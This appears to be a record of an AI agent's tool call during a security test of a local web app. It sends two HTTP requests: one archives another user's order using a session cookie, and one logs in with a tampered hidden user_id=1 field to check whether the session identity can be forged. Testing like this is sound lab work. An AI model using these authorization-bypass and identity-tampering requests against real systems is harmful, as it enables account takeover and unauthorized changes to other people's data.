# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"expectations":"若 200 则证明可将他人订单归档（越权写）；预期 401","identifier":"archive_foreign_order","params":{"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxMDAzMn0.aw10MQ.XR7UGs9W4JWu1WqjZIBhjnXDJzA"},"method":"GET","redirect-times":0,"save-packet":true,"timeout":10,"url":"http://127.0.0.1:32911/order/300001/archive"},"reason":"测试对非本人订单 300001 调用 archive，验证是否校验归属","tool_name":"do_http_request"},{"expectations":"若 Set-Cookie 变为 user_id=1 则证明会话身份可被客户端指定","identifier":"login_userid_tamper","params":{"form":{"password":"test","user_id":"1","username":"test"},"method":"POST","redirect-times":0,"save-packet":true,"timeout":10,"url":"http://127.0.0.1:32911/password/test"},"reason":"使用 test 密码但篡改隐藏域 user_id=1，验证登录后 session 是否采用客户端 user_id","tool_name":"do_http_request"}],"identifier":"archive_foreign_and_login_tamper"}
```

